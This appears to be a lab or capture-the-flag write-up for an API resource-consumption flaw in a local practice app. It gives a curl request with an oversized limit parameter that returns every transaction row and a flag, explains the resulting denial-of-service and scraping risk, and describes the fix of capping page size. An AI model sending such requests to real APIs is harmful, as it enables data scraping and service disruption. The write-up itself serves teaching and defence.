# API4: Unrestricted Resource Consumption

**Hint:** Transaction history takes `limit`. Who decides how big it can be? Ada has a long history.
(You'll need to be Ada: API2 shows how.)

## Exploit

```bash
curl -si "http://127.0.0.1:8000/api/v2/accounts/1/transactions?limit=100000" -H "Authorization: Bearer <token for ada>"
```

All 2,500 rows come back in one response, and the `X-Ledgerline-Flag` header holds the flag.

## Why it works

The client chooses the page size, so one request can make the server read, serialise and send as much
as the database holds. Repeated in parallel, that's a cheap denial of service, or a fast way to
scrape everything an API can reach.

## Fix

`routes/core.py`, `transactions()`: `limit` is capped at 100 and anything larger is refused with `422`
(the client pages with `offset`). A real deployment would add rate limits and request timeouts too.
